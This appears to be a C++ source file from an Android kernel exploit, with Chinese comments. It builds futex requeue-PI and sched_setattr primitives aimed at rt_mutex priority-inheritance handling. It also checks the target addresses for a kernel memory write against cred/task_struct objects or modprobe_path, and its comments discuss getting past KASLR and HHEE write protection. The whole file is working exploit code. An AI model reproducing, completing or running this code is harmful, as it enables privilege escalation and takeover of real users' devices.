#include <cstring>
#include <fcntl.h>
#include "prim.h"
#include "../tools.h"
#include "../const.h"
#include <string>
#include <linux/futex.h>
#include <fstream>
#include <unistd.h>
#include <sys/syscall.h>
#include <ctime>
// NDK r23 的 <linux/sched/types.h> 与 bionic <sched.h> 的 sched_param 冲突，这里只定义用到的 sched_attr
struct sched_attr {
    unsigned int size;
    unsigned int sched_policy;
    unsigned long long sched_flags;
    int sched_nice;
    unsigned int sched_priority;
    unsigned long long sched_runtime, sched_deadline, sched_period;
};
using std::cout, std::endl, std::dec, std::hex;


void Prim::check_addr(int layout) {
    // 开写前地址保险（SKIP_ADDR_GUARD=1 可关）。只能兜明显越界，不保证不崩。
    // 真正可写的只有两类地址：
    //   1) 镜像里的普通数据段 [LINK_DATA_START, LINK_DATA_END)，即 _sdata.._end；
    //   2) 线性映射 [PAGE_OFFSET, PAGE_END)，task_struct/cred 等 slab 对象在这里。
    // 不能写：
    //   .text/.rodata  —— RO（线性别名也被 mark_linear_text_alias_ro() 改成 RO）；
    //   .init.*        —— free_initmem 已还给 buddy，可能被复用；
    //   __init_end.._sdata —— prmem 区：modprobe_path/poweroff_cmd 在 .data..prmem_wr，
    //       真机 HHEE 在场时被 mark_wr_data_wr() 设成 RO+ROWM，只能经 wr_*() 的 HVC 写。
    // 注意：线性映射里也包含内核镜像物理页的别名（text/rodata 只读、init 已释放），
    // 用户态无法区分，所以第 2 条只是粗筛，不能当成“一定可写”的保证。
    Print print("地址校验");
    if (!getenv("SKIP_ADDR_GUARD")) {
        if (layout >= waiter_layout.size()) {
            print.err("无效的 waiter 布局编号: layout=", layout);
            exit(1);
        }
        if (SLOT > LINK_SLOT_MAX) {
            print.err("SLOT 槽位超限: SLOT=", SLOT, " > 上限 ", LINK_SLOT_MAX);
            exit(1);
        }
        const unsigned long data_start = LINK_DATA_START + slide, data_end = LINK_DATA_END + slide;
        auto in = [](unsigned long a, unsigned long n, unsigned long lo, unsigned long hi) {
            return a >= lo && a + n <= hi;
        };
        auto writable = [&](unsigned long a, unsigned long n) {
            return in(a, n, data_start, data_end) ||
                   in(a, n, LINK_LINEAR_START, LINK_LINEAR_END);
        };
        if (!writable(VICTIM, 8)) {
            print.err("VICTIM=", ultohex(VICTIM, true), " 超出可写内核数据段/线性映射范围 [",
                      ultohex(data_start, true), ", ", ultohex(data_end, true), ")");
            exit(1);
        }
        if (layout != 2) { // 2号布局PAYLOAD 固定为 0
            if ((PAYLOAD & 3ULL) != 0) {
                // parent_color要求低2位为颜色，所以无需8字节对齐
                print.err("PAYLOAD=", ultohex(PAYLOAD, true), " 未满足 4 字节对齐要求");
                exit(1);
            }
            // 0号布局寄生写 [PAYLOAD, PAYLOAD+8)；1号布局写 [PAYLOAD+8, PAYLOAD+16)
            unsigned long n = (layout == 1) ? 16 : 8;
            if (!writable(PAYLOAD, n)) {
                print.err("PAYLOAD=", ultohex(PAYLOAD, true), " 超出可写内核数据段/线性映射范围 [",
                          ultohex(data_start, true), ", ", ultohex(data_end, true), ")");
                exit(1);
            }
        }
    }
}

long Prim::lock_pi(int *uaddr) {
    return syscall(__NR_futex, uaddr, FUTEX_LOCK_PI | FUTEX_PRIVATE_FLAG, 0, 0, 0, 0);
}
long Prim::unlock_pi(int *uaddr) {
    return syscall(__NR_futex, uaddr, FUTEX_UNLOCK_PI | FUTEX_PRIVATE_FLAG, 0, 0, 0, 0);
}
long Prim::wait_requeue_pi(int *uaddr, int *uaddr2) {
    timespec to{};
    clock_gettime(CLOCK_MONOTONIC, &to);
    to.tv_sec += 1;
    return syscall(__NR_futex, uaddr, FUTEX_WAIT_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 0, &to, uaddr2, 0);
}
long Prim::cmp_requeue_pi(int *uaddr, int *uaddr2, int cmpval) {
    return syscall(__NR_futex, uaddr, FUTEX_CMP_REQUEUE_PI | FUTEX_PRIVATE_FLAG, 1, 0, uaddr2, cmpval);
}
long Prim::sched_setattr_batch(long tid) {
    // 每发必须真的改点东西：__sched_setscheduler() 在
    // policy == p->policy && nice 未变 时会直接 return 0，
    // 根本走不到 rt_mutex_adjust_pi(p)，这一发就白消费了。
    sched_attr a{}; a.size = sizeof(a);
    a.sched_policy = (SLOT & 1) ? SCHED_OTHER : SCHED_BATCH;
    a.sched_nice = getenv("E4C_NICE0") ? 0 : 19; // E4c: 保持 W nice0 → oldprio==newprio(120)，时间片也大
    return syscall(__NR_sched_setattr, tid, &a, 0);
}

long Prim::sched_setattr_policy(long tid, int policy) {
    sched_attr a{}; a.size = sizeof(a);
    a.sched_policy = policy;
    a.sched_nice = 19;
    return syscall(__NR_sched_setattr, tid, &a, 0);
}
